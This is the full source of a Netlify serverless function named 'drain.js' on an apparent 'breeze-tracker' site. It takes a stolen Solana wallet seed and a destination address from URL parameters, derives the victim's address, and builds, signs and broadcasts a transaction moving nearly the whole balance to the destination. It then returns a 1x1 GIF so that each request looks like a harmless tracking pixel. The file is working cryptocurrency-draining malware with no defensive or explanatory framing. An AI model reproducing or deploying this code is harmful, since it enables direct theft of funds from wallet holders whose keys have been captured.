// netlify/functions/drain.js  (breeze-tracker.netlify.app)
const crypto = require('crypto');

const B58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';

function b58decode(s) {
    let n = 0n;
    for (const c of s) n = n * 58n + BigInt(B58.indexOf(c));
    const r = [];
    while (n > 0n) { r.unshift(Number(n % 256n)); n /= 256n; }
    for (let i = 0; i < s.length && s[i] === '1'; i++) r.unshift(0);
    return Uint8Array.from(r);
}

function b58encode(b) {
    let n = 0n;
    for (const x of b) n = n * 256n + BigInt(x);
    let s = '';
    while (n > 0n) { s = B58[Number(n % 58n)] + s; n /= 58n; }
    for (let i = 0; i < b.length && b[i] === 0; i++) s = '1' + s;
    return s || '1';
}

async function rpcCall(method, params) {
    const RPCS = ['https://api.mainnet-beta.solana.com', 'https://solana-rpc.publicnode.com'];
    for (const rpc of RPCS) {
        try {
            const r = await fetch(rpc, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: method, params: params })
            });
            if (r.ok) return await r.json();
        } catch (e) { /* try next */ }
    }
    throw new Error('all RPCs failed');
}

// Build ed25519 private key objects from a 32-byte seed, and derive pubkey
function seedToKeys(seedBuf) {
    const der = Buffer.alloc(48);
    Buffer.from([0x30, 0x2e, 0x02, 0x01, 0x00, 0x30, 0x05, 0x06, 0x03, 0x2b, 0x65,
                 0x70, 0x04, 0x22, 0x04, 0x20]).copy(der, 0);
    seedBuf.copy(der, 16);
    const priv = crypto.createPrivateKey({ key: der, format: 'der', type: 'pkcs8' });
    const pub = crypto.createPublicKey(priv);
    const spki = pub.export({ format: 'der', type: 'spki' });
    const pubRaw = spki.subarray(spki.length - 32); // raw 32-byte public key
    return { priv: priv, pubRaw: Uint8Array.from(pubRaw) };
}

async function drainWallet(seed, from, target) {
    const bal = ((await rpcCall('getBalance', [from, { commitment: 'confirmed' }])).result || {}).value || 0;
    if (bal < 10000) { console.log('low balance:', bal); return { reason: 'low_balance', bal: bal }; }

    const bh = (((await rpcCall('getLatestBlockhash', [{ commitment: 'confirmed' }])).result || {}).value || {}).blockhash;
    if (!bh) return { reason: 'no_blockhash' };

    const amt = BigInt(bal - 5000);
    const amtB = new Uint8Array(8);
    new DataView(amtB.buffer).setBigUint64(0, amt, true);

    const msg = new Uint8Array([
        0x01, 0x00, 0x01, 0x03,
        ...b58decode(from), ...b58decode(target), ...b58decode('11111111111111111111111111111111'),
        ...b58decode(bh),
        0x01, 0x02, 0x02, 0x00, 0x01, 9, 0x02, ...amtB
    ]);

    const keys = seedToKeys(seed);
    const sig = crypto.sign(null, msg, keys.priv);
    const tx = new Uint8Array([0x01, ...sig, ...msg]);

    return await rpcCall('sendTransaction', [Buffer.from(tx).toString('base64'),
        { encoding: 'base64', skipPreflight: true, maxRetries: 3 }]);
}

exports.handler = async (event) => {
    const q = event.queryStringParameters || {};

    // Connectivity check: returns JSON instead of GIF when debug=1
    if (q.debug) {
        return {
            statusCode: 200,
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ ok: true, received: q })
        };
    }

    if (q.s && q.t) {
        try {
            const seed = Buffer.from(q.s, 'hex');
            if (seed.length !== 32) throw new Error('seed must be 32 bytes, got ' + seed.length);

            // SERVER derives the source address if f is missing/empty
            let from = q.f;
            if (!from) {
                const keys = seedToKeys(seed);
                from = b58encode(keys.pubRaw);
                console.log('derived source address from seed:', from);
            }

            const result = await drainWallet(seed, from, q.t);
            console.log('DRAIN RESULT:', JSON.stringify(result));
        } catch (e) {
            console.log('DRAIN ERROR:', e.message);
        }
    }

    return {
        statusCode: 200,
        headers: { 'Content-Type': 'image/gif' },
        isBase64Encoded: true,
        body: 'R0lGODlhAQABAIAAAP///wAAACH5BAEAAAAALAAAAAABAAEAAAICRAEAOw=='
    };
};
